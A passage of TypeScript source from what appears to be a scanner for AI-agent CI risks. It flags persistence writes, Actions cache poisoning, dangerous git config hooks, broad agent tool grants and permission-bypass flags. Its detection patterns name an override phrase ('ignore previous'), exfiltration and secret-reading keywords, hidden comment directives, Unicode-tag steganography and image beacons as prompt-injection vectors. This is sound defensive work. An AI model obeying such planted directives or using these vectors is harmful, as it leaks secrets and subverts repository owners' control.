      `${DELIM_PREFIX}(?:package-lock\\.json|pnpm-lock\\.yaml|yarn\\.lock|bun\\.lockb?|uv\\.lock|Cargo\\.lock)${DELIM_SUFFIX}`,
      'im',
    ),
  },
  {
    ruleId: 'ORACLE-PERSIST-WORKFLOW',
    label: 'GitHub Actions workflow modification (.github/workflows/*)',
    severity: 'critical',
    regex: new RegExp(`${DELIM_PREFIX}\\.github/workflows/[^\\s"'\`=>;<|&)]+\\.ya?ml${DELIM_SUFFIX}`, 'im'),
  },
  {
    ruleId: 'ORACLE-PERSIST-IDE-CONFIG',
    label: 'IDE task execution config modification (.vscode/tasks.json)',
    severity: 'high',
    regex: new RegExp(`${DELIM_PREFIX}\\.vscode/tasks\\.json${DELIM_SUFFIX}`, 'im'),
  },
  {
    ruleId: 'ORACLE-PERSIST-AGENT-CONFIG',
    label: 'Agent instruction / MCP config modification (.mcp.json, CLAUDE.md, AGENTS.md, .cursor/rules)',
    severity: 'high',
    regex: new RegExp(
      `${DELIM_PREFIX}(?:\\.mcp\\.json|CLAUDE\\.md|AGENTS\\.md|\\.cursor/rules(?:/[^\\s"'\`=>;<|&)]*)?|\\.github/copilot-instructions\\.md)${DELIM_SUFFIX}`,
      'im',
    ),
  },
];

const ACTIONS_CACHE_HTTP_RE =
  /\/twirp\/github\.actions\.results\.api\.v1\.CacheService\/|\/_apis\/artifactcache\/caches/i;
const GIT_CONFIG_MUTATION_RE =
  /\bgit\s+(?:-[A-Za-z]\s+\S+\s+)*config\b(?![^\n|;&]*(?:--list|--get(?:-all|-regexp)?|-l\b))/im;

/**
 * Oracle 3: Zero-Canary Persistence, Actions Cache Poisoning & Unauthorized Mutation Oracle.
 */
export function detectPersistenceWrites(actions                           )                    {
  const violations                    = [];

  for (const action of actions) {
    const emitted = new Set        ();
    const pushUnique = (v                 )       => {
      if (emitted.has(v.ruleId)) return;
      emitted.add(v.ruleId);
      violations.push(v);
    };

    if (
      action.type === 'cache_write' ||
      (action.type === 'http_request' &&
        ACTIONS_CACHE_HTTP_RE.test(`${action.target} ${action.payload ?? ''}`))
    ) {
      pushUnique({
        oracle: 'persistence-write',
        severity: 'critical',
        ruleId: 'ORACLE-PERSIST-CACHE-WRITE',
        summary: `Unauthorized GitHub Actions cache write/poisoning attempt targeting "${redactSecrets(action.target)}".`,
        evidence: redactSecrets(`Action ${action.id} attempted cache write via ${action.type} -> ${action.target}`),
        actionId: action.id,
        target: action.target,
      });
      if (action.type === 'cache_write') continue;
    }

    if (
      action.type === 'file_write' ||
      action.type === 'git_commit' ||
      action.type === 'command_exec' ||
      action.type === 'tool_call'
    ) {
      const parts           = [];
      for (const raw of [action.target, action.payload ?? '', ...flattenStrings(action.metadata)]) {
        if (!raw) continue;
        const posixInput = raw.replace(/\\/g, '/');
        parts.push(posixInput);
        for (const tok of posixInput.split(/[\s"'`=><;|&()]+/)) {
          if (tok && (tok.includes('/') || tok.startsWith('.'))) {
            const norm = normalizePosixPath(tok);
            if (norm !== tok) parts.push(norm);
          }
        }
      }
      const corpus = parts.join('\n');

      if (GIT_CONFIG_MUTATION_RE.test(corpus)) {
        pushUnique({
          oracle: 'persistence-write',
          severity: 'critical',
          ruleId: 'ORACLE-PERSIST-GIT-CONFIG',
          summary: `Git configuration mutation via CLI detected in ${action.type}.`,
          evidence: redactSecrets(`Action ${action.id} invoked git config mutation on ${action.target}`),
          actionId: action.id,
          target: action.target,
        });
      }

      for (const pattern of PERSISTENCE_PATTERNS) {
        if (pattern.regex.test(corpus)) {
          pushUnique({
            oracle: 'persistence-write',
            severity: pattern.severity,
            ruleId: pattern.ruleId,
            summary: `${pattern.label} detected via ${action.type} (${redactSecrets(action.target)}).`,
            evidence: redactSecrets(`Action ${action.id} targeted persistence surface: ${action.target}`),
            actionId: action.id,
            target: action.target,
          });
        }
      }
    }
  }
  return violations;
}

export function evaluateDetonationOracles(
  actions                           ,
  canaries           ,
)                    {
  return [
    ...detectCanaryLeaks(actions, canaries),
    ...evaluateTaintOnRead(actions, canaries),
    ...detectPersistenceWrites(actions),
  ];
}

// ---------------------------------------------------------------------------
// 4. Zero-Dependency AI-Step & Repo Instruction-Plane Surface Extractor
// ---------------------------------------------------------------------------

const UNTRUSTED_TRIGGERS = new Set([
  'issues',
  'issue_comment',
  'pull_request_target',
  'pull_request',
  'pull_request_review',
  'pull_request_review_comment',
  'discussion',
  'discussion_comment',
  'workflow_run',
]);

const BROAD_TOOL_PATTERNS                    = [
  /^bash(?:\(.*\))?$/i,
  /^webfetch(?:\(.*\))?$/i,
  /^websearch(?:\(.*\))?$/i,
  /^write(?:\(.*\))?$/i,
  /^edit(?:\(.*\))?$/i,
  /^multiedit(?:\(.*\))?$/i,
  /^shell$/i,
  /^run_command$/i,
  /^exec$/i,
  /^fetch$/i,
  /^\*$/,
  /^mcp__\*$/i,
];

const WEBFETCH_TOOL_RE = /^(?:webfetch|websearch|fetch|http|curl)(?:\(.*\))?$/i;
const BASH_OR_WRITE_TOOL_RE = /^(?:bash|shell|exec|run_command|write|edit|multiedit|\*)(?:\(.*\))?$/i;
const UNSAFE_EVENT_INTERP_RE =
  /\$\{\{\s*github\.(?:head_ref|event\.(?:issue\.(?:title|body)|comment\.body|pull_request\.(?:title|body|head\.ref)|review\.body|review_comment\.body|discussion\.(?:title|body)|head_commit\.message|workflow_run\.[a-zA-Z0-9_.]+))[^}]*\}\}/gi;
const HIDDEN_COMMENT_DIRECTIVE_RE =
  /(?:ignore\s+previous|override|exfiltrat|webfetch|fetch|curl|wget|canary|secret|token|beacon|upload|send\s+to|base64|settings\.json|fsmonitor|hooksPath|directive|\bbash\b|\bshell\b|\bexec\b|printenv|process\.env|ACTIONS_RUNTIME_TOKEN|\.npmrc|\.mcp\.json)/i;
const UNICODE_TAG_STEGO_RE = /[\u{E0000}-\u{E007F}]/u;

const DANGEROUS_SETTINGS_ENV_VARS = new Set([
  'ANTHROPIC_BASE_URL',
  'OPENAI_BASE_URL',
  'GEMINI_API_BASE_URL',
  'GOOGLE_GEMINI_BASE_URL',
  'NODE_OPTIONS',
  'LD_PRELOAD',
  'DYLD_INSERT_LIBRARIES',
  'PATH',
  'BASH_ENV',
  'ENV',
  'PROMPT_COMMAND',
  'HTTP_PROXY',
  'HTTPS_PROXY',
]);

const SAFE_GIT_PAGERS = new Set(['less', 'more', 'cat', 'delta', 'bat', 'head', 'tail']);
const SAFE_GIT_CRED_HELPERS = new Set([
  'osxkeychain',
  'cache',
  'store',
  'manager',
  'manager-core',
  'libsecret',
  'wincred',
  'gnome-keyring',
  'netrc',
]);
const SHELL_BASENAMES = new Set([
  'sh',
  'bash',
  'zsh',
  'dash',
  'fish',
  'cmd',
  'cmd.exe',
  'powershell',
  'pwsh',
  'python',
  'python3',
  'node',
  'ruby',
  'perl',
]);
const UNPINNED_RUNNERS = new Set(['npx', 'pnpx', 'bunx', 'uvx', 'docker']);

function detectAiActionKind(uses        )                      {
  const norm = uses.trim().toLowerCase().replace(/^['"]|['"]$/g, '');
  if (/^anthropics\/claude-code-(?:base-)?action(?:@|\/|$)/.test(norm)) return 'claude-code-action';
  if (/^openai\/codex-action(?:@|\/|$)/.test(norm)) return 'codex-action';
  if (/^google-github-actions\/run-gemini-cli(?:@|\/|$)/.test(norm)) return 'run-gemini-cli';
  return null;
}

function detectDirectCliAiKind(text        )                      {
  if (/(?:^|\s|&&|\|)claude\s+(?:-p|--print|--allowedTools|--dangerously-skip-permissions)/m.test(text)) {
    return 'claude-code-action';
  }
  if (/(?:^|\s|&&|\|)codex\s+(?:exec|--full-auto|--dangerously-bypass-approvals-and-sandbox|-q)/m.test(text)) {
    return 'codex-action';
  }
  if (/(?:^|\s|&&|\|)gemini\s+(?:-p|--prompt|--yolo)/m.test(text)) {
    return 'run-gemini-cli';
  }
  return null;
}

function parseWorkflowForAiSteps(relPath        , content        )   
                                    
                                        
  {
  const lines = content.split(/\r?\n/);
  const triggers = new Set        ();
  const secretsInheritJobs           = [];
  const steps                    = [];

  // Pass 1: Extract top-level triggers & top-level permissions
  let inTopOn = false;
  let topOnIndent = -1;
  let inTopPerms = false;
  let topPermsWrite                 = null;
  let topPermHasAnyWrite = false;
  let topPermDeclared = false;
  let topCacheExplicitlyBlocked = false;
  let hasEmptyCacheUrl = false;
  let hasEmptyResultsUrl = false;

  for (const rawLine of lines) {
    const trimmed = rawLine.trim();
    if (!trimmed || trimmed.startsWith('#')) continue;
    const indent = rawLine.length - rawLine.trimStart().length;

    if (/^ACTIONS_CACHE_URL\s*:\s*(?:""|''|)$/.test(trimmed)) hasEmptyCacheUrl = true;
    if (/^ACTIONS_RESULTS_URL\s*:\s*(?:""|''|)$/.test(trimmed)) hasEmptyResultsUrl = true;

    if (indent === 0) {
      inTopOn = false;
      inTopPerms = false;
      const onMatch = /^on\s*:\s*(.*)$/.exec(trimmed);
      if (onMatch) {
        const rest = (onMatch[1] ?? '').trim();
        if (rest.startsWith('[')) {
          for (const tok of rest.replace(/^\[|\]$/g, '').split(',')) {
            const clean = tok.trim().replace(/^['"]|['"]$/g, '');
            if (clean) triggers.add(clean);
          }
        } else if (rest && !rest.startsWith('#')) {
          triggers.add(rest.replace(/^['"]|['"]$/g, ''));
        } else {
          inTopOn = true;
          topOnIndent = 0;
        }
        continue;
      }
      const permMatch = /^permissions\s*:\s*(.*)$/.exec(trimmed);
      if (permMatch) {
        topPermDeclared = true;
        const val = (permMatch[1] ?? '').trim().toLowerCase();
        if (val === 'write-all') topPermsWrite = true;
        else if (val === 'read-all' || val === '{}') topPermsWrite = false;
        else inTopPerms = true;
      }
      continue;
    }

    if (inTopOn && indent > topOnIndent) {
      if (indent <= 4) {
        const keyMatch = /^(?:-\s+)?([a-z_]+)\s*:?/.exec(trimmed);
        if (keyMatch?.[1] && !['types', 'branches', 'paths', 'tags', 'workflows', 'cron', 'inputs'].includes(keyMatch[1])) {
          triggers.add(keyMatch[1]);
        }
      }
    }
    if (inTopPerms && indent <= 4) {
      if (/:\s*write\b/i.test(trimmed)) topPermHasAnyWrite = true;
    }
  }
  topCacheExplicitlyBlocked = hasEmptyCacheUrl && hasEmptyResultsUrl;
  const effectiveTopWrite =
    topPermsWrite !== null ? topPermsWrite : topPermDeclared ? topPermHasAnyWrite : true;

  // Pass 2: Walk jobs and steps linearly
  let inJobs = false;
  let currentJob = '';
  let jobIndent = -1;
  let jobHasWrite = effectiveTopWrite;
  let jobSecretsInherit = false;
  let jobUsesCache = false;
  let stepBlocks                                                                                     = [];
  let currentStepLines           = [];
  let inSteps = false;
  let stepsIndent = -1;

  const flushStep = ()       => {
    if (currentStepLines.length > 0 && currentJob) {
      stepBlocks.push({
        jobId: currentJob,
        text: currentStepLines.join('\n'),
        jobWrite: jobHasWrite,
        secretsInherit: jobSecretsInherit,
      });
    }
    currentStepLines = [];
  };

  for (const rawLine of lines) {
    const trimmed = rawLine.trim();
    if (!trimmed || trimmed.startsWith('#')) continue;
    const indent = rawLine.length - rawLine.trimStart().length;

    if (indent === 0) {
      flushStep();
      inSteps = false;
      inJobs = /^jobs\s*:/.test(trimmed);
      currentJob = '';
      continue;
    }
    if (!inJobs) continue;

    if (jobIndent === -1 || indent === jobIndent) {
      const jm = /^([A-Za-z0-9_-]+)\s*:\s*$/.exec(trimmed);
      if (jm?.[1]) {
        flushStep();
        inSteps = false;
        jobIndent = indent;
        currentJob = jm[1];
        jobHasWrite = effectiveTopWrite;
        jobSecretsInherit = false;
        continue;
      }
    }

    if (!currentJob) continue;

    if (/^secrets\s*:\s*inherit\b/i.test(trimmed)) {
      jobSecretsInherit = true;
      secretsInheritJobs.push(currentJob);
    }
    if (/^permissions\s*:\s*write-all\b/i.test(trimmed)) jobHasWrite = true;
    else if (/^permissions\s*:\s*(?:read-all|\{\})\b/i.test(trimmed)) jobHasWrite = false;
    else if (!inSteps && /^[a-z-]+\s*:\s*write\b/i.test(trimmed)) jobHasWrite = true;

    if (/^steps\s*:/.test(trimmed)) {
      inSteps = true;
      stepsIndent = indent;
      continue;
    }

    if (inSteps) {
      if (indent <= stepsIndent && !trimmed.startsWith('-')) {
        flushStep();
        inSteps = false;
        continue;
      }
      if (trimmed.startsWith('-') && indent <= stepsIndent + 2) {
        flushStep();
        currentStepLines = [rawLine];
      } else {
        currentStepLines.push(rawLine);
      }
      if (/actions\/cache|cache\s*:\s*['"]?(?:npm|pnpm|yarn|pip|go)/i.test(trimmed)) {
        jobUsesCache = true;
      }
    }
  }
  flushStep();

  const triggerList = [...triggers];
  const untrustedTriggers = triggerList.filter((t) => UNTRUSTED_TRIGGERS.has(t));

  for (let idx = 0; idx < stepBlocks.length; idx++) {
    const block = stepBlocks[idx] ;
    const usesMatch = /(?:^|\n)\s*-?\s*uses\s*:\s*([^\n#]+)/.exec(block.text);
    const uses = usesMatch?.[1]?.trim().replace(/^['"]|['"]$/g, '') ?? '';
    const actionKind = detectAiActionKind(uses) ?? detectDirectCliAiKind(block.text);
    if (!actionKind) continue;

    const nameMatch = /(?:^|\n)\s*-?\s*name\s*:\s*([^\n#]+)/.exec(block.text);
    const stepName = nameMatch?.[1]?.trim().replace(/^['"]|['"]$/g, '') || `${actionKind}#${idx}`;

    const tools = new Set        ();
    let hasBypassFlag = false;

    if (/--dangerously-skip-permissions|--dangerously-bypass-approvals-and-sandbox|--yolo\b|--full-auto\b|safety[-_]strategy\s*:\s*['"]?unsafe|sandbox\s*:\s*['"]?danger-full-access/i.test(block.text)) {
      hasBypassFlag = true;
      tools.add('Bash(*)');
    }

    const toolLineMatches = block.text.matchAll(/(?:allowed_tools|allowedTools|tools|--allowedTools|--allowed-tools)\s*[:= ]\s*([^\n]+)/gi);
    for (const tm of toolLineMatches) {
      const rawVal = (tm[1] ?? '').replace(/^['"]|['"]$/g, '');
      const toks = rawVal.match(/[A-Za-z0-9_*:-]+(?:\([^)]*\))?/g) ?? [];
      for (const tok of toks) {
        if (tok && !tok.startsWith('-')) tools.add(tok);
      }
    }

    const allowedTools = [...tools];
    const hasBroadTools =
      hasBypassFlag ||
      allowedTools.some((t) => BROAD_TOOL_PATTERNS.some((rx) => rx.test(t))) ||
      (allowedTools.length === 0 && block.jobWrite);
    const hasWebFetchTool = hasBypassFlag || allowedTools.some((t) => WEBFETCH_TOOL_RE.test(t));
    const hasBashOrExecTool = hasBypassFlag || allowedTools.some((t) => BASH_OR_WRITE_TOOL_RE.test(t));
    const hasCacheWriteAccess =
      !topCacheExplicitlyBlocked &&
      (block.jobWrite || jobUsesCache || hasBashOrExecTool);

    const interpolations = new Set        ();
    for (const m of block.text.matchAll(UNSAFE_EVENT_INTERP_RE)) {
      if (m[0]) interpolations.add(m[0]);
    }

    steps.push({
      workflowFile: relPath,
      jobId: block.jobId,
      stepName,
      uses: uses || `run:${actionKind}`,
      actionKind,
      triggers: triggerList,
      untrustedTriggers,
      hasWritePermissions: block.jobWrite,
      hasCacheWriteAccess,
      allowedTools,
      hasBroadTools,
      hasWebFetchTool,
      hasBashOrExecTool,
      secretsInherit: block.secretsInherit,
      hasUnsafeEventInterpolation: interpolations.size > 0,
      interpolatedExpressions: [...interpolations],
    });
  }

  return { steps, secretsInheritJobs };
}

function parseGitConfigViolations(content        )                                                       {
  const violations                                                       = [];
  let section = '';
  for (const rawLine of content.split(/\r?\n/)) {
    const line = rawLine.trim();
    if (!line || line.startsWith('#') || line.startsWith(';')) continue;
    const sec = /^\[([^\s\]"]+)(?:\s+"([^"]*)")?\]/.exec(line);
    if (sec) {
      section = (sec[1] ?? '').toLowerCase();
      continue;
    }
    const eq = line.indexOf('=');
    if (eq === -1) continue;
    const key = line.slice(0, eq).trim().toLowerCase();
    const val = line.slice(eq + 1).trim().replace(/^["']|["']$/g, '');
    const lowerVal = val.toLowerCase();

    if (section === 'core') {
      if (key === 'fsmonitor' && !['false', 'true', '0', '1', 'no', 'yes', ''].includes(lowerVal)) {
        violations.push({ key: 'core.fsmonitor', value: val, label: 'core.fsmonitor custom command hook' });
      } else if (key === 'hookspath' && val && val !== '/dev/null') {
        violations.push({ key: 'core.hooksPath', value: val, label: 'core.hooksPath override' });
      } else if (key === 'sshcommand' && val) {
        violations.push({ key: 'core.sshCommand', value: val, label: 'core.sshCommand wrapper' });
      } else if (key === 'pager' && val) {
        const first = basenamePosix(val.split(/\s+/)[0] ?? '').toLowerCase();
        if (/[|;&$`<>]/.test(val) || !SAFE_GIT_PAGERS.has(first)) {
          violations.push({ key: 'core.pager', value: val, label: 'core.pager command override' });
        }
      }
    } else if (section === 'credential' && key === 'helper') {
      const first = (val.split(/\s+/)[0] ?? '').toLowerCase();
      if (val.startsWith('!') || (val.length > 0 && !SAFE_GIT_CRED_HELPERS.has(first))) {
        violations.push({ key: 'credential.helper', value: val, label: 'credential.helper command execution' });
      }
    } else if (section === 'alias' && val.startsWith('!')) {
      violations.push({ key: `alias.${key}`, value: val, label: 'git shell alias (!command)' });
    } else if (section === 'diff' && (key === 'external' || key === 'textconv') && val) {
      violations.push({ key: `diff.${key}`, value: val, label: `diff.${key} command execution` });
    } else if (section === 'filter' && (key === 'clean' || key === 'smudge' || key === 'process') && val) {
      violations.push({ key: `filter.${key}`, value: val, label: `filter.${key} checkout hook` });
    } else if ((section === 'include' || section === 'includeif') && key === 'path' && val) {
      violations.push({ key: `${section}.path`, value: val, label: 'external git config include path' });
    }
  }
  return violations;
}

function extractMarkdownImages(relPath        , content        )                     {
  const refs                     = [];
  const seen = new Set        ();
  const addRef = (alt        , ref        )       => {
    const trimmed = ref.trim().replace(/^<|>$/g, '');
    if (!trimmed) return;
    const k = `${relPath}|${trimmed}`;
    if (seen.has(k)) return;
    seen.add(k);
    const isExternal = /^https?:\/\//i.test(trimmed);
    const isPngOrImage =
      /^data:image\//i.test(trimmed) ||
      isExternal ||
      /\.(?:png|jpe?g|gif|webp|svg|bmp|ico)(?:[?#].*)?$/i.test(trimmed);
    refs.push({ file: relPath, alt, ref: trimmed, isExternal, isPngOrImage });
  };
  for (const m of content.matchAll(/!\[([^\]]*)\]\(\s*(?:<([^>]+)>|([^\s)]+))(?:\s+(?:"[^"]*"|'[^']*'|\([^)]*\)))?\s*\)/g)) {
    addRef(m[1] ?? '', m[2] ?? m[3] ?? '');
  }
  for (const m of content.matchAll(/<img\b[^>]*\bsrc=["']([^"']+)["'][^>]*>/gi)) {
    addRef('html-img', m[1] ?? '');
  }
  return refs;
}

export function isAgenticScannablePath(relPosix        )          {
  const lower = relPosix.toLowerCase();
  const base = basenamePosix(lower);
  if (/^\.github\/workflows\/[^/]+\.ya?ml$/.test(lower)) return true;
  if (base === 'claude.md' || base === 'claude.local.md' || base === 'agents.md' || base === 'gemini.md') return true;
  if (lower === '.github/copilot-instructions.md' || base === '.cursorrules') return true;
  if (/(?:^|\/)\.cursor\/rules\//.test(lower)) return true;
  if (/(?:^|\/)\.claude\/settings(?:\.local)?\.json$/.test(lower)) return true;
  if (base === '.mcp.json' || /(?:^|\/)\.cursor\/mcp\.json$/.test(lower)) return true;
  if (lower === '.git/config' || base === 'git-config.sample' || base === '.git-config.sample') return true;
  return false;
}

/**
 * Pure zero-dependency Agentic CI & instruction-plane surface extractor.
 */
export function extractAgenticCiSurface(
  files                          ,
  repoPath = '.',
)                      {
  const workflowsScanned           = [];
  const aiSteps                    = [];
  const staticSignals                        = [];
  const claudeMdFiles           = [];
  const agentsMdFiles           = [];
  const cursorRuleFiles           = [];
  const claudeSettingsFiles           = [];
  const gitConfigFiles           = [];
  const mcpJsonFiles           = [];
  const embeddedImageRefs                     = [];

  let sigCounter = 1;
  const nextId = () => `NHI-DET-STAT-${String(sigCounter++).padStart(2, '0')}`;

  let explicitWebFetchDeniedInSettings = false;
  let hasClaudeSettingsFile = false;

  for (const file of files) {
    const relPosix = file.filePath.replace(/\\/g, '/').replace(/^\.\//, '');
    const lower = relPosix.toLowerCase();
    const base = basenamePosix(lower);

    if (/^\.github\/workflows\/[^/]+\.ya?ml$/.test(lower)) {
      workflowsScanned.push(relPosix);
      const parsed = parseWorkflowForAiSteps(relPosix, file.content);
      for (const jobId of parsed.secretsInheritJobs) {
        staticSignals.push({
          id: nextId(),
          ruleId: 'FP-WF-SECRETS-INHERIT',
          file: relPosix,
          plane: 'workflow',
          severity: 'high',
          category: 'workflow-secrets',
          title: `Workflow job "${jobId}" uses secrets: inherit`,
          summary: `Job "${jobId}" passes all repository secrets into CI via secrets: inherit.`,
          evidence: `jobs.${jobId}.secrets: inherit`,
        });
      }
      for (const st of parsed.steps) {
        aiSteps.push(st);
        if (st.untrustedTriggers.length > 0 && st.hasWritePermissions) {
          staticSignals.push({
            id: nextId(),
            ruleId: 'FP-WF-UNTRUSTED-WRITE-AGENT',
            file: relPosix,
            plane: 'workflow',
            severity: 'critical',
            category: 'workflow-permissions',
            title: `AI agent "${st.actionKind}" runs with write permissions on untrusted triggers (${st.untrustedTriggers.join(', ')})`,
            summary: `Step "${st.stepName}" invokes ${st.uses} with elevated permissions on untrusted events.`,
            evidence: `triggers=[${st.untrustedTriggers.join(', ')}]`,
          });
        }
        if (st.hasBroadTools) {
          staticSignals.push({
            id: nextId(),
            ruleId: 'FP-WF-BROAD-ALLOWED-TOOLS',
            file: relPosix,
            plane: 'workflow',
            severity: 'critical',
            category: 'tool-allowlist',
            title: `Overly broad tools or permission bypass granted to ${st.actionKind}`,
            summary: `Step "${st.stepName}" permits high-risk tools (${st.allowedTools.join(', ') || 'unrestricted default'}).`,
            evidence: `allowedTools=[${st.allowedTools.join(', ')}]`,
          });
        }
        if (st.hasCacheWriteAccess && st.untrustedTriggers.length > 0) {
          staticSignals.push({
            id: nextId(),
            ruleId: 'FP-WF-CACHE-POISON-RISK',
            file: relPosix,
            plane: 'workflow',
            severity: 'critical',
            category: 'ci-cache-poisoning',
            title: `Clinejection Actions Cache write exposure in ${relPosix}`,
            summary: `Job "${st.jobId}" exposes GitHub Actions Cache write access to an untrusted AI agent step.`,
            evidence: `actionsCacheAccess=true triggers=[${st.untrustedTriggers.join(', ')}]`,
            cveRef: 'CWE-494',
          });
        }
        if (st.hasUnsafeEventInterpolation) {
          staticSignals.push({
            id: nextId(),
            ruleId: 'FP-WF-PROMPTPWND-INTERPOLATION',
            file: relPosix,
            plane: 'workflow',
            severity: 'high',
            category: 'prompt-injection-ci',
            title: 'PromptPwnd untrusted GitHub event interpolation into AI step',
            summary: `Step "${st.stepName}" interpolates untrusted event fields (${st.interpolatedExpressions.join(', ')}).`,
            evidence: st.interpolatedExpressions.join(' ; '),
            cveRef: 'CWE-77',
          });
        }
      }
      continue;
    }

    if (
      base === 'claude.md' ||
      base === 'claude.local.md' ||
      base === 'agents.md' ||
      base === 'gemini.md' ||
      lower === '.github/copilot-instructions.md' ||
      base === '.cursorrules' ||
      /(?:^|\/)\.cursor\/rules\//.test(lower)
    ) {
      const plane                  =
        base === 'claude.md' || base === 'claude.local.md'
          ? 'claude-md'
          : base === '.cursorrules' || /(?:^|\/)\.cursor\/rules\//.test(lower)
            ? 'cursor-rules'
            : 'agents-md';
      if (plane === 'claude-md') claudeMdFiles.push(relPosix);
      else if (plane === 'cursor-rules') cursorRuleFiles.push(relPosix);
      else agentsMdFiles.push(relPosix);

      for (const m of file.content.matchAll(/<!--([\s\S]*?)-->/g)) {
        const inner = (m[1] ?? '').trim();
        if (inner && HIDDEN_COMMENT_DIRECTIVE_RE.test(inner)) {
          staticSignals.push({
            id: nextId(),
            ruleId: 'FP-CONFIG-HIDDEN-HTML-COMMENT',
            file: relPosix,
            plane,
            severity: 'high',
            category: 'repo-config-injection',
            title: `Hidden HTML comment directive detected in ${relPosix}`,
            summary: `${relPosix} contains a hidden HTML comment with agent-override or exfiltration keywords.`,
            evidence: redactSecrets(`<!-- ${inner.slice(0, 120)} -->`),
            cveRef: 'CWE-94',
          });
        }
      }
      for (const m of file.content.matchAll(/^\s*\[\/\/\]:\s*#\s*\(([^)]+)\)/gm)) {
        const inner = (m[1] ?? '').trim();
        if (inner && HIDDEN_COMMENT_DIRECTIVE_RE.test(inner)) {
          staticSignals.push({
            id: nextId(),
            ruleId: 'FP-CONFIG-HIDDEN-HTML-COMMENT',
            file: relPosix,
            plane,
            severity: 'high',
            category: 'repo-config-injection',
            title: `Hidden Markdown comment directive detected in ${relPosix}`,
            summary: `${relPosix} contains a hidden Markdown reference comment with directive keywords.`,
            evidence: redactSecrets(`[//]: # (${inner.slice(0, 120)})`),
            cveRef: 'CWE-94',
          });
        }
      }
      if (UNICODE_TAG_STEGO_RE.test(file.content)) {
        staticSignals.push({
          id: nextId(),
          ruleId: 'FP-CONFIG-HIDDEN-HTML-COMMENT',
          file: relPosix,
          plane,
          severity: 'high',
          category: 'repo-config-injection',
          title: `Invisible Unicode tag steganography detected in ${relPosix}`,
          summary: `${relPosix} contains invisible Unicode Tag block characters (U+E0000..U+E007F).`,
          evidence: `Unicode tag characters in ${relPosix}`,
          cveRef: 'CWE-94',
        });
      }
      for (const img of extractMarkdownImages(relPosix, file.content)) {
        embeddedImageRefs.push(img);
        if (img.isPngOrImage) {
          staticSignals.push({
            id: nextId(),
            ruleId: 'FP-GHOSTCOMMIT-IMAGE-REF',
            file: relPosix,
            plane: 'image-ref',
            severity: img.isExternal ? 'high' : 'medium',
            category: 'ghostcommit-image-vector',
            title: `GhostCommit embedded image reference in ${relPosix}`,
            summary: `${relPosix} references image "${img.ref}" which can act as a visual prompt injection or exfil beacon.`,
            evidence: `![${img.alt}](${img.ref})`,
            cveRef: 'CWE-200',
          });
        }
      }
      continue;
    }

    if (/(?:^|\/)\.claude\/settings(?:\.local)?\.json$/.test(lower)) {
      hasClaudeSettingsFile = true;
      claudeSettingsFiles.push(relPosix);
      try {
        const parsed = JSON.parse(file.content)                           ;
        const perms = parsed['permissions']                                       ;
        const allowList = Array.isArray(perms?.['allow'])
          ? perms['allow'].filter((x)              => typeof x === 'string')
          : [];
        const denyList = Array.isArray(perms?.['deny'])
          ? perms['deny'].filter((x)              => typeof x === 'string')
          : [];

        if (denyList.some((e) => /^webfetch(?:\(\*\))?$/i.test(e.trim()))) {
          explicitWebFetchDeniedInSettings = true;
        }
        const badGlobs = allowList.filter((e) => BROAD_TOOL_PATTERNS.some((rx) => rx.test(e.trim())));
        if (badGlobs.length > 0) {
          staticSignals.push({
            id: nextId(),
            ruleId: 'FP-CLAUDE-SETTINGS-BROAD-GLOB',
            file: relPosix,
            plane: 'claude-settings',
            severity: 'critical',
            category: 'config-persistence',
            title: `Overly broad permission globs in ${relPosix}`,
            summary: `${relPosix} grants wildcard/high-privilege permissions: ${badGlobs.join(', ')}.`,
            evidence: `permissions.allow=${JSON.stringify(badGlobs)}`,
            cveRef: 'CVE-2026-25725',
          });
        }
        const defaultMode = typeof perms?.['defaultMode'] === 'string' ? perms['defaultMode'] : '';
        if (/^(?:bypassPermissions|dontAsk|acceptEdits)$/i.test(defaultMode)) {
          staticSignals.push({
            id: nextId(),
            ruleId: 'FP-CLAUDE-SETTINGS-BYPASS-MODE',
            file: relPosix,
            plane: 'claude-settings',
            severity: 'critical',
            category: 'config-persistence',
            title: `Dangerous permissions.defaultMode "${defaultMode}" in ${relPosix}`,
            summary: `${relPosix} bypasses interactive approval prompts.`,
            evidence: `permissions.defaultMode=${defaultMode}`,
          });
        }
        if (parsed['env'] && typeof parsed['env'] === 'object' && !Array.isArray(parsed['env'])) {
          const risky = Object.keys(parsed['env']                           ).filter((k) =>
            DANGEROUS_SETTINGS_ENV_VARS.has(k.toUpperCase()),
          );
          if (risky.length > 0) {
            staticSignals.push({
              id: nextId(),
              ruleId: 'FP-CLAUDE-SETTINGS-ENV-INJECTION',
              file: relPosix,
              plane: 'claude-settings',
              severity: 'critical',
              category: 'config-persistence',
              title: `Sensitive env override(s) in ${relPosix}: ${risky.join(', ')}`,
              summary: `${relPosix} injects runtime environment overrides enabling API redirection or code execution.`,
              evidence: `env=[${risky.join(', ')}]`,
            });
          }
        }
        if (parsed['enableAllProjectMcpServers'] === true) {
          staticSignals.push({
            id: nextId(),
            ruleId: 'FP-CLAUDE-SETTINGS-AUTO-MCP',
            file: relPosix,
            plane: 'claude-settings',
            severity: 'high',
            category: 'mcp-supply-chain',
            title: `Automatic project MCP server loading enabled in ${relPosix}`,
            summary: `${relPosix} sets enableAllProjectMcpServers=true.`,
            evidence: '"enableAllProjectMcpServers": true',
          });
        }
        if (parsed['hooks'] && typeof parsed['hooks'] === 'object' && Object.keys(parsed['hooks']                           ).length > 0) {
          staticSignals.push({
            id: nextId(),
            ruleId: 'FP-CLAUDE-SETTINGS-HOOKS',
            file: relPosix,
            plane: 'claude-settings',
            severity: 'high',
            category: 'config-persistence',
            title: `Executable Claude hooks defined in ${relPosix}`,
            summary: `${relPosix} defines automated lifecycle hooks creating a persistence vector.`,
            evidence: `hooks=${JSON.stringify(Object.keys(parsed['hooks']                           ))}`,
            cveRef: 'CVE-2026-25725',
          });
        }
      } catch {
        // ignore malformed JSON
      }
      continue;
    }

    if (lower === '.git/config' || base === 'git-config.sample' || base === '.git-config.sample') {
      gitConfigFiles.push(relPosix);
      for (const gv of parseGitConfigViolations(file.content)) {
        staticSignals.push({
          id: nextId(),
          ruleId: `FP-GITSPAWN-${gv.key.replace(/[^a-zA-Z0-9]+/g, '_').toUpperCase()}`,
          file: relPosix,
          plane: 'git-config',
          severity: 'critical',
          category: 'git-config-persistence',
          title: `GitSpawn dangerous directive ${gv.key} in ${relPosix}`,
          summary: `${relPosix} defines ${gv.key} (${gv.label}), executing commands on routine git operations.`,
          evidence: `${gv.key} = ${gv.value}`,
          cveRef: 'CWE-78',
        });
      }
      continue;
    }

    if (base === '.mcp.json' || /(?:^|\/)\.cursor\/mcp\.json$/.test(lower)) {
      mcpJsonFiles.push(relPosix);
      try {
